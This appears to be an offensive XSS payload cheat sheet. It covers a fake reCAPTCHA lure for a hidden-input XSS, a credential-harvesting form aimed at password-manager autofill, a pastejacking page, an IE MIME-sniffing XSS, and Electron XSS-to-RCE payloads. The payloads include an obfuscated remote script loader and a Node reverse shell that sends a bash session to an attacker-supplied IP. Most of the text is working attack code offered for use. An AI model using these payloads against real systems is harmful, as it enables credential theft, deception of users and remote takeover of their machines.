## Exploit hidden input XSS

```html
<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width">
  <link href="https://fonts.googleapis.com/css?family=Roboto" rel="stylesheet">
  <title>JS Bin</title>
  <style type="text/css">
    body {
      font-family: 'Roboto', sans-serif;
    }

    .logo {
      height: 30px;
      margin: 5px 10px;
      float: left;
    }

    h3 {
      border-bottom: 1px solid #d4dff6;
      color: #292636;
      font-size: 32px;
      font-weight: 300;
      letter-spacing: -.02em;
      line-height: 1.3em;
      margin: 20px 0 0 0;
      padding: 0 15px 18px 15px;
    }

    .wrapper iframe {
      margin: 30px;
    }

    #edit-with-js-bin {
      display: none !important;
    }
  </style>
</head>
<body>
  <img class="logo" src="https://www.google.com/recaptcha/intro/comingsoon/reCAPTCHA_logo.png" alt="">
  <h3>Please verify you are not a robot by pressing ALT + SHIFT + X</h3>
  <div class="wrapper">
    <iframe src="https://www.google.com/recaptcha/api2/anchor?k=6Le-wvkSAAAAAPBMRTvw0Q4Muexq9bi0DJwx_mJ-&co=aHR0cHM6Ly93d3cuZ29vZ2xlLmNvbTo0NDM.&hl=en&v=r20170823151541&size=normal&cb=q10i4ohlnep" frameborder="0" scrolling="no" width="304" height="78"></iframe>
  </div>
  <iframe src="" frameborder="0" height="1px" width="1px" onload="this.contentWindow.focus()" src="http://example.com/"></iframe>
</body>
</html>
```

## Steal credentials from password managers

Since the form is located on the same page thanks to XSS, some password managers will happily fill out the form

```html
<form action="https://example.com" method="POST">
   <input type="text" name="username" value="">
   <input type="password" name="password" value="">
   <input type="submit" value="Submit">
</form>
```

## Pastejacking

```html
<!DOCTYPE html>
<html>
<head>
  <title>Pastejacking the XSS payload</title>
  <style type="text/css">
    html {
      line-height: 1.15;
      -ms-text-size-adjust: 100%;
      -webkit-text-size-adjust: 100%;
    }
    body {
      margin: 0;
      text-align: center;
      font-family: sans-serif;
      background: #eee;
    }
    .card {
      padding: 30px;
      margin: 65px;
      background: #fff;
      border: 1px solid grey;
    }
    h1 {
      font-size: 2em;
      margin-bottom: 0.67em;
    }
    br {
      margin-bottom: 0.67em;
    }
  </style>
</head>
<body>

  <div class="card">
    <h1>Verify your email address</h1>

    <p>In order to start using your ACME account, you need to confirm your email address.</p>

    <b>http://example.com/verify/123456789</b>
    <br>
    <small>If you did not sign up for this account you can ignore this email and the account will be deleted.</small>
  </div>

  <script>
    // Pastejacking demo by https://github.com/dxa4481/Pastejacking
    function copyTextToClipboard(text) {
      var textArea = document.createElement("textarea");
      textArea.style.position = 'fixed';
      textArea.style.top = 0;
      textArea.style.left = 0;
      textArea.style.width = '2em';
      textArea.style.height = '2em';
      textArea.style.padding = 0;
      textArea.style.border = 'none';
      textArea.style.outline = 'none';
      textArea.style.boxShadow = 'none';
      textArea.style.background = 'transparent';
      textArea.value = text;
      document.body.appendChild(textArea);
      textArea.select();

      try {
        var successful = document.execCommand('copy');
        var msg = successful ? 'successful' : 'unsuccessful';
        console.log('Copying text command was ' + msg);
      } catch (err) {
        console.log('Oops, unable to copy');
      }

      document.body.removeChild(textArea);
    }

    document.addEventListener('keydown', function(event) {
        var ms = 800;  
        var start = new Date().getTime();
        var end = start;
        while(end < start + ms) {
            end = new Date().getTime();
        } 
        copyTextToClipboard('http//example.com/verify/123456789?q="><svg/onload=alert(1)>"\n');
    });
  </script>
</body>
</html>
```

## `application/json` XSS in IE by abusing Mime Sniffing behaviour

This attack was described in [Cure53](https://cure53.de/)'s "[Browser Security White Paper](https://github.com/cure53/browser-sec-whitepaper)".

> The first edge case here is a frame redirect working on MSIE11. It is possible to cause
XSS from within an `application/json` response by loading it in an iframe that uses a very
fast navigation pattern. This approach would confuse MSIE11 about the actual Content-
Type - which is benign JSON in this case - and have it rendered as HTML instead.
The code provided below illustrates the attack 

The malicious HTML page contains:

```html
<iframe id=x src="redir.php"></iframe>
<script>x.location.reload()</script>
```

Where `redir.php` is a PHP file on the attacker's host seving the following code:

```php
<?php
header('location: https://victim.com/benign.json')
?>
```

`benign.json` contains the XSS payload that will then execute in IE.

```json
{"xss":"<script>alert(1)</script>"}
```

## Electron XSS to RCE

### Popping Gnome calculator on Ubuntu

Serve the following from the attacker's page.

```js
var Process = process.binding('process_wrap').Process;
var proc = new Process();
proc.onexit = function(a,b) {};
var env = process.env;
var env_ = [];
for (var key in env) env_.push(key+'='+env[key]);
proc.spawn({file:'/usr/bin/gnome-calculator',cwd:null,windowsVerbatimArguments:false,detached:false,envPairs:env_,stdio:[{type:'ignore'},{type:'ignore'},{type:'ignore'}]});
```

Encode the following payload pointing to the script above in `eval(String.fromCharCode(x,x,x))` format. You can use https://www.martineve.com/2007/05/15/javascript-eval-string-fromcharcode-encoder/ to do this.

```js
var js = document.createElement('script'); js.type = 'text/javascript'; js.src = 'http://example.com/script.js'; document.body.appendChild(js);
```

Your final XSS payload should look like this.

```html
<img src=x onerror=eval(String.fromCharCode(...))>
```

### Creating a reverse shell on Ubuntu

Make sure to replace `your_ip_goes_here` with your host and follow the same steps as above to import the malicious script into the vulnerable Electron application.

```js
var net = require("net"), sh = require("child_process").exec("/bin/bash");
var client = new net.Socket();
client.connect(8080, "your_ip_goes_here", function(){client.pipe(sh.stdin);sh.stdout.pipe(client);
sh.stderr.pipe(client);});
```